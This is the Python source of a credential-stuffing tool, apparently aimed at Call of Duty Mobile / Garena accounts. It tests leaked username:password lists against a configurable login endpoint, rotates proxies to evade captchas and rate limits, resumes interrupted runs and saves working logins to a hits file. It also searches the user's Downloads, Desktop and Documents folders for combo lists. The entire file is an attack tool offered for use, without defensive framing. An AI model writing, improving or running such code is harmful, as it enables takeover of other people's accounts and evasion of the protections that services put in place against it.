#!/usr/bin/env python3
"""
CODM combo checker  —  username:password list -> live / dead / banned / captcha

Usage:
    python codm_checker.py                       <- auto-finds the combo list
    python codm_checker.py --input combos.txt
    python codm_checker.py --input combos.txt --profile garena --workers 10 --rps 8
    python codm_checker.py --input combos.txt --proxies proxies.txt --captcha-mode rotate
    python codm_checker.py --probe "known_good_user:pass" "known_bad_user:pass"

Outputs (in --outdir):
    hits.txt            username:password for every live account
    hits_detail.jsonl   full response detail for live accounts
    results.jsonl       one line per combo (status, http code, detail)
    unknown_samples.jsonl  raw samples for anything the classifier could not sort
    progress is printed to stderr every few seconds

Resume: re-run with the same --outdir; already-checked combos are skipped.
"""

import argparse
import json
import os
import random
import re
import sys
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import urlparse

try:
    import requests
except ImportError:
    sys.stderr.write("Missing dependency. Run:  pip install requests\n")
    sys.exit(1)

try:
    import urllib3
    urllib3.disable_warnings()
except Exception:
    pass


SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))
DEFAULT_CONFIG = os.path.join(SCRIPT_DIR, "config.json")


# --------------------------------------------------------------------------- #
# config
# --------------------------------------------------------------------------- #

def load_config(path):
    with open(path, "r", encoding="utf-8") as f:
        return json.load(f)


# --------------------------------------------------------------------------- #
# proxy pool
# --------------------------------------------------------------------------- #

def parse_proxy(line):
    """Accepts host:port | host:port:user:pass | scheme://user:pass@host:port -> url"""
    line = line.strip()
    if not line or line.startswith("#"):
        return None
    if "://" in line:
        return line
    parts = line.split(":")
    if len(parts) == 2:
        return "http://%s:%s" % (parts[0], parts[1])
    if len(parts) == 4:
        return "http://%s:%s@%s:%s" % (parts[2], parts[3], parts[0], parts[1])
    return None


class ProxyPool:
    def __init__(self, urls, max_fail=3, cooldown=180):
        self.urls = list(urls)
        self.max_fail = max_fail
        self.cooldown = cooldown
        self.lock = threading.Lock()
        self.fails = {u: 0 for u in self.urls}
        self.dead_until = {}
        self.idx = 0

    def __bool__(self):
        return bool(self.urls)

    def get(self):
        if not self.urls:
            return None
        with self.lock:
            now = time.time()
            for _ in range(len(self.urls)):
                u = self.urls[self.idx % len(self.urls)]
                self.idx += 1
                if self.dead_until.get(u, 0) <= now:
                    return u
            # everything is cooling down -> use the one that recovers soonest
            u = min(self.urls, key=lambda x: self.dead_until.get(x, 0))
            return u

    def ok(self, url):
        if not url:
            return
        with self.lock:
            self.fails[url] = 0

    def fail(self, url):
        if not url:
            return
        with self.lock:
            self.fails[url] = self.fails.get(url, 0) + 1
            if self.fails[url] >= self.max_fail:
                self.dead_until[url] = time.time() + self.cooldown
                self.fails[url] = 0


# --------------------------------------------------------------------------- #
# rate limiter
# --------------------------------------------------------------------------- #

class RateLimiter:
    def __init__(self, rps):
        self.interval = 1.0 / rps if rps and rps > 0 else 0.0
        self.lock = threading.Lock()
        self.next_at = 0.0

    def wait(self):
        if not self.interval:
            return
        with self.lock:
            now = time.time()
            if self.next_at < now:
                self.next_at = now
            self.next_at += self.interval
            delay = self.next_at - now
        if delay > 0:
            time.sleep(delay)


# --------------------------------------------------------------------------- #
# classification
# --------------------------------------------------------------------------- #

def dig(obj, path):
    cur = obj
    for key in path.split("."):
        if isinstance(cur, dict) and key in cur:
            cur = cur[key]
        else:
            return None
    return cur


def compile_rules(profile):
    rules = list(profile.get("rules", []))
    rules.sort(key=lambda r: r.get("priority", 50))
    for r in rules:
        if "regex" in r:
            try:
                r["_re"] = re.compile(r["regex"], re.I)
            except re.error as e:
                raise SystemExit("Bad regex in rule %r: %s" % (r, e))
    return rules


def classify(rules, body, body_json, status_code, cookies):
    for r in rules:
        st = r.get("status")
        if st is None:
            continue
        if "http" in r and status_code == r["http"] and not r.get("regex"):
            return st, r.get("note", "")
        if "_re" in r and r["_re"].search(body or ""):
            return st, r.get("note", "")
        if "json_key" in r and body_json is not None:
            val = dig(body_json, r["json_key"])
            if "json_equals" in r:
                if val == r["json_equals"]:
                    return st, r.get("note", "")
            elif val not in (None, "", 0, False):
                return st, r.get("note", "")
        if "cookie" in r and r["cookie"] in (cookies or {}):
            return st, r.get("note", "")
    return "UNKNOWN", ""


# --------------------------------------------------------------------------- #
# request builder
# --------------------------------------------------------------------------- #

def fill(val, user, pwd, extra=None):
    """Replace {user} {pass} placeholders in strings / dicts."""
    if isinstance(val, dict):
        return {k: fill(v, user, pwd, extra) for k, v in val.items()}
    if isinstance(val, list):
        return [fill(v, user, pwd, extra) for v in val]
    if isinstance(val, str):
        out = val.replace("{user}", user).replace("{pass}", pwd)
        if extra:
            for k, v in extra.items():
                out = out.replace("{%s}" % k, str(v))
        return out
    return val


def do_request(session, profile, user, pwd, timeout, extra=None):
    method = profile.get("method", "POST").upper()
    url = fill(profile["url"], user, pwd, extra)
    params = fill(profile.get("params", {}), user, pwd, extra)
    form = fill(profile.get("form", {}), user, pwd, extra)
    data = fill(profile.get("data", {}), user, pwd, extra)
    headers = dict(profile.get("headers", {}))
    headers.setdefault("User-Agent", profile.get(
        "user_agent",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        "(KHTML, like Gecko) Chrome/124.0 Safari/537.36"))
    headers = fill(headers, user, pwd, extra)

    kwargs = {
        "params": params or None,
        "headers": headers,
        "timeout": timeout,
        "allow_redirects": profile.get("allow_redirects", True),
        "verify": profile.get("verify_ssl", False),
        "proxies": session.proxies,
    }
    if form and profile.get("form_encoding", "form") == "json":
        kwargs["json"] = form
    elif form:
        kwargs["data"] = form
    if data and not form:
        kwargs["json"] = data

    return session.request(method, url, **kwargs)


# --------------------------------------------------------------------------- #
# worker
# --------------------------------------------------------------------------- #

class Checker:
    def __init__(self, cfg, args, profile_name):
        self.cfg = cfg
        self.args = args
        self.profile = cfg["profiles"][profile_name]
        self.profile_name = profile_name
        self.rules = compile_rules(self.profile)
        self.limiter = RateLimiter(args.rps)
        self.lock = threading.Lock()
        self.counts = {"HIT": 0, "BAD": 0, "BANNED": 0, "CAPTCHA": 0,
                       "RATELIMIT": 0, "ERROR": 0, "UNKNOWN": 0}
        self.done = 0
        self.total = 0
        self.start_time = time.time()

        self.outdir = args.outdir
        os.makedirs(self.outdir, exist_ok=True)
        self.f_hits = os.path.join(self.outdir, "hits.txt")
        self.f_hits_detail = os.path.join(self.outdir, "hits_detail.jsonl")
        self.f_results = os.path.join(self.outdir, "results.jsonl")
        self.f_unknown = os.path.join(self.outdir, "unknown_samples.jsonl")

        self.seen_done = set()
        if not args.no_resume:
            self._load_done()

        self._io_lock = threading.Lock()
        self._stop = threading.Event()

    # ---- resume ------------------------------------------------------------ #
    def _load_done(self):
        if not os.path.exists(self.f_results):
            return
        try:
            with open(self.f_results, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    try:
                        rec = json.loads(line)
                    except Exception:
                        continue
                    if rec.get("status") in ("ERROR",):
                        continue  # retry network errors on resume
                    self.seen_done.add((rec.get("u", ""), rec.get("p", "")))
        except Exception as e:
            sys.stderr.write("resume load warning: %s\n" % e)

    # ---- io ---------------------------------------------------------------- #
    def _append(self, path, line):
        with self._io_lock:
            with open(path, "a", encoding="utf-8") as f:
                f.write(line + "\n")
                f.flush()

    # ---- proxy session ----------------------------------------------------- #
    def _new_session(self, proxy_url):
        s = requests.Session()
        if proxy_url:
            s.proxies = {"http": proxy_url, "https": proxy_url}
        else:
            s.proxies = {}
        s.headers.update(self.profile.get("headers", {}))
        return s

    # ---- one combo --------------------------------------------------------- #
    def check_one(self, combo, pool):
        user, pwd = combo
        if combo in self.seen_done:
            return

        attempts = max(1, self.args.retries)
        for attempt in range(attempts):
            proxy_url = pool.get() if pool else None
            session = self._new_session(proxy_url)
            try:
                self.limiter.wait()
                resp = do_request(session, self.profile, user, pwd,
                                  self.args.timeout)
                body = resp.text or ""
                status_code = resp.status_code
                try:
                    body_json = resp.json()
                except Exception:
                    body_json = None
                cookies = session.cookies.get_dict()

                # hard http-level handling
                if status_code == 429:
                    status, note = "RATELIMIT", "http 429"
                elif status_code == 407:
                    status, note = "ERROR", "proxy auth failed"
                else:
                    status, note = classify(self.rules, body, body_json,
                                            status_code, cookies)

                if status == "CAPTCHA":
                    if self.args.captcha_mode == "rotate" and pool:
                        pool.fail(proxy_url)
                        if attempt < attempts - 1:
                            continue
                    elif self.args.captcha_mode == "pause":
                        time.sleep(self.args.captcha_pause)
                        if attempt < attempts - 1:
                            continue
                elif status == "RATELIMIT":
                    if pool:
                        pool.fail(proxy_url)
                    time.sleep(0.5 + random.random())
                    if attempt < attempts - 1:
                        continue
                else:
                    if pool:
                        pool.ok(proxy_url)

                self._record(combo, status, status_code, note, body, body_json,
                             proxy_url)
                return
            except requests.RequestException as e:
                if pool:
                    pool.fail(proxy_url)
                if attempt >= attempts - 1:
                    self._record(combo, "ERROR", 0, str(e)[:200], "", None,
                                 proxy_url)
                    return
                time.sleep(0.3 + random.random() * 0.5)
            finally:
                session.close()

    # ---- record ------------------------------------------------------------ #
    def _record(self, combo, status, http_code, note, body, body_json, proxy_url):
        user, pwd = combo
        with self.lock:
            self.counts[status] = self.counts.get(status, 0) + 1
            self.done += 1
            self.seen_done.add(combo)

        rec = {
            "u": user, "p": pwd, "status": status, "http": http_code,
            "note": note, "proxy": bool(proxy_url),
            "ts": int(time.time()),
        }
        self._append(self.f_results, json.dumps(rec, ensure_ascii=False))

        if status == "HIT":
            self._append(self.f_hits, "%s:%s" % (user, pwd))
            detail = dict(rec)
            detail["snippet"] = (body or "")[:500]
            if body_json is not None:
                detail["json"] = body_json
            self._append(self.f_hits_detail, json.dumps(detail, ensure_ascii=False))

        if status == "UNKNOWN":
            sample = {"status": status, "http": http_code, "body": (body or "")[:1000]}
            self._append(self.f_unknown, json.dumps(sample, ensure_ascii=False))
            if not self._stop.is_set():
                sys.stderr.write(
                    "\n[!] UNKNOWN response at http %s - sample saved to "
                    "unknown_samples.jsonl; run --probe or tune config rules\n"
                    % http_code)

    # ---- progress ---------------------------------------------------------- #
    def start_progress(self):
        def loop():
            last = self.done
            last_t = time.time()
            while not self._stop.wait(self.args.progress_every):
                with self.lock:
                    d = self.done
                    c = dict(self.counts)
                now = time.time()
                rps = (d - last) / max(0.001, now - last_t)
                last, last_t = d, now
                eta = ((self.total - d) / rps) if rps > 0.01 and self.total else 0
                sys.stderr.write(
                    "\r[%d/%d] hit=%d bad=%d ban=%d cap=%d rl=%d err=%d unk=%d "
                    "| %.1f/s | eta %s    " % (
                        d, self.total, c.get("HIT", 0), c.get("BAD", 0),
                        c.get("BANNED", 0), c.get("CAPTCHA", 0),
                        c.get("RATELIMIT", 0), c.get("ERROR", 0),
                        c.get("UNKNOWN", 0), rps,
                        time.strftime("%H:%M:%S", time.gmtime(eta)) if eta else "-"))
                sys.stderr.flush()
        t = threading.Thread(target=loop, daemon=True)
        t.start()
        return t

    # ---- run --------------------------------------------------------------- #
    def run(self, combos):
        self.total = len(combos)
        proxies = []
        if self.args.proxies:
            with open(self.args.proxies, "r", encoding="utf-8", errors="ignore") as f:
                for line in f:
                    p = parse_proxy(line)
                    if p:
                        proxies.append(p)
        pool = ProxyPool(proxies) if proxies else None
        if self.args.proxies and not proxies:
            sys.stderr.write("proxies file given but no valid proxies parsed; running direct\n")

        if pool:
            sys.stderr.write("loaded %d proxies\n" % len(proxies))
        else:
            sys.stderr.write("no proxy list -> running direct\n")

        sys.stderr.write("checking %d combos against profile '%s' "
                         "(workers=%d rps=%s)\n" % (
                             len(combos), self.profile_name, self.args.workers,
                             self.args.rps or "unlimited"))
        self.start_progress()

        def task(combo):
            try:
                self.check_one(combo, pool)
            except Exception as e:
                sys.stderr.write("\nworker error %r: %s\n" % (combo[0], e))
                self._record(combo, "ERROR", 0, "worker: %s" % str(e)[:200],
                             "", None, None)

        with ThreadPoolExecutor(max_workers=self.args.workers) as ex:
            try:
                list(ex.map(task, combos))
            except KeyboardInterrupt:
                self._stop.set()
                sys.stderr.write("\ninterrupted - saved progress, resume by "
                                 "re-running with same --outdir\n")

        self._stop.set()
        time.sleep(0.2)
        sys.stderr.write("\n\nDONE in %.1fs\n" % (time.time() - self.start_time))
        for k in ("HIT", "BAD", "BANNED", "CAPTCHA", "RATELIMIT", "ERROR", "UNKNOWN"):
            sys.stderr.write("  %-10s %d\n" % (k, self.counts.get(k, 0)))
        sys.stderr.write("hits -> %s\n" % self.f_hits)
        sys.stderr.write("detail -> %s\n" % self.f_results)


# --------------------------------------------------------------------------- #
# input / probe
# --------------------------------------------------------------------------- #

def load_combos(path):
    combos = []
    seen = set()
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for line in f:
            line = line.strip()
            if not line or line.startswith("#") or ":" not in line:
                continue
            u, p = line.split(":", 1)
            u, p = u.strip(), p.strip()
            if not u or not p:
                continue
            key = (u, p)
            if key in seen:
                continue
            seen.add(key)
            combos.append(key)
    return combos


def probe(cfg, profile_name, combos, timeout):
    prof = cfg["profiles"][profile_name]
    print("== PROBE profile '%s' ==" % profile_name)
    print("url:", prof.get("url"))
    for u, p in combos:
        s = requests.Session()
        try:
            r = do_request(s, prof, u, p, timeout)
            body = r.text or ""
            print("\n-- %s:%s" % (u, p))
            print("http", r.status_code, "| cookies", list(s.cookies.get_dict().keys()))
            print("final url:", r.url)
            print("body[:800]:", body[:800].replace("\n", " ")[:800])
        except requests.RequestException as e:
            print("\n-- %s:%s -> request error: %s" % (u, p, e))
        finally:
            s.close()
    print("\nTip: compare the good vs bad output above and edit the rules "
          "in config.json so the differences match HIT / BAD.")


# --------------------------------------------------------------------------- #
# main
# --------------------------------------------------------------------------- #

def looks_like_combos(path):
    """True if the file has at least a few username:password lines."""
    try:
        with open(path, "r", encoding="utf-8", errors="ignore") as f:
            seen = 0
            for i, line in enumerate(f):
                if i > 200:
                    break
                s = line.strip()
                if not s:
                    continue
                if ":" in s and " " not in s and not s.lower().startswith("http"):
                    seen += 1
                    if seen >= 3:
                        return True
    except OSError:
        pass
    return False


def _search_dirs():
    """Folders where a combo list might live, in priority order."""
    home = os.path.expanduser("~")
    dirs = [os.getcwd(), SCRIPT_DIR]
    for base in (os.getcwd(), SCRIPT_DIR):
        parent = os.path.dirname(base)
        if parent and parent != base:
            dirs.append(parent)
    for sub in ("Downloads", "Desktop", "Documents"):
        p = os.path.join(home, sub)
        if os.path.isdir(p):
            dirs.append(p)
    dirs.append(home)
    out, seen = [], set()
    for d in dirs:
        if d and d not in seen:
            seen.add(d)
            out.append(d)
    return out


def find_default_combos():
    """Look for a combo list next to the script, in the cwd, or in common folders."""
    names = ("combos.txt", "codm_upass.txt", "combo.txt", "input.txt")
    dirs = _search_dirs()
    seen = set()
    candidates = []
    for d in dirs:
        for n in names:
            p = os.path.join(d, n)
            if p not in seen and os.path.isfile(p):
                seen.add(p)
                candidates.append(p)
    for d in dirs:
        try:
            for f in sorted(os.listdir(d)):
                p = os.path.join(d, f)
                if (f.lower().endswith(".txt")
                        and "prox" not in f.lower()
                        and "readme" not in f.lower()
                        and p not in seen
                        and os.path.isfile(p)):
                    seen.add(p)
                    candidates.append(p)
        except OSError:
            continue
    # Fallback: prefer the biggest txt that looks like a combo list
    rest = [p for p in candidates if looks_like_combos(p)]
    if rest:
        try:
            rest.sort(key=lambda p: os.path.getsize(p), reverse=True)
        except OSError:
            pass
        return rest[0]
    return None


def main():
    ap = argparse.ArgumentParser(description="CODM username:password combo checker")
    ap.add_argument("input_file", nargs="?", metavar="COMBOS.txt",
                    help="combos file (same as --input)")
    ap.add_argument("--input", "-i", help="combos file (username:password per line)")
    ap.add_argument("--config", default=DEFAULT_CONFIG)
    ap.add_argument("--profile", default=None,
                    help="profile name from config (default: config['default_profile'])")
    ap.add_argument("--outdir", default="out")
    ap.add_argument("--workers", type=int, default=8)
    ap.add_argument("--rps", type=float, default=5.0,
                    help="global requests per second cap (0 = unlimited)")
    ap.add_argument("--timeout", type=float, default=15.0)
    ap.add_argument("--retries", type=int, default=3)
    ap.add_argument("--proxies", default=None, help="proxies file")
    ap.add_argument("--captcha-mode", choices=["off", "pause", "rotate"],
                    default="off")
    ap.add_argument("--captcha-pause", type=float, default=20.0)
    ap.add_argument("--progress-every", type=float, default=5.0)
    ap.add_argument("--no-resume", action="store_true")
    ap.add_argument("--probe", nargs="+", metavar="user:pass",
                    help="dump raw responses for one or more combos and exit")
    args = ap.parse_args()

    cfg = load_config(args.config)
    profile_name = args.profile or cfg.get("default_profile", "garena")
    if profile_name not in cfg["profiles"]:
        sys.exit("unknown profile '%s' (have: %s)" % (
            profile_name, ", ".join(cfg["profiles"].keys())))

    if args.probe:
        probe(cfg, profile_name, load_combos_from_args(args.probe), args.timeout)
        return

    input_path = args.input or args.input_file or find_default_combos()
    if not input_path and sys.stdin is not None and sys.stdin.isatty() and not args.probe:
        print("No combo list found automatically (looked next to the script, in this folder,"
              " Downloads/Desktop/Documents).")
        try:
            answer = input("Drag the combos .txt file into this window and press Enter"
                           " (or just press Enter to quit): ").strip().strip('"').strip("'")
        except EOFError:
            answer = ""
        if answer and os.path.isfile(answer):
            input_path = answer
    if not input_path:
        ap.error("no combos file found. Main fix: put codm_upass.txt (or any .txt with"
                 " user:pass lines) in the SAME folder as codm_checker.py and run it again."
                 " Or drag the file onto the script. Or pass it:"
                 " python codm_checker.py codm_upass.txt")

    print("Using combos file: %s" % input_path)
    combos = load_combos(input_path)
    if not combos:
        sys.exit("no valid combos found in %s" % input_path)

    checker = Checker(cfg, args, profile_name)
    checker.run(combos)


def load_combos_from_args(items):
    out = []
    for it in items:
        if ":" in it:
            u, p = it.split(":", 1)
            out.append((u.strip(), p.strip()))
    return out


if __name__ == "__main__":
    main()
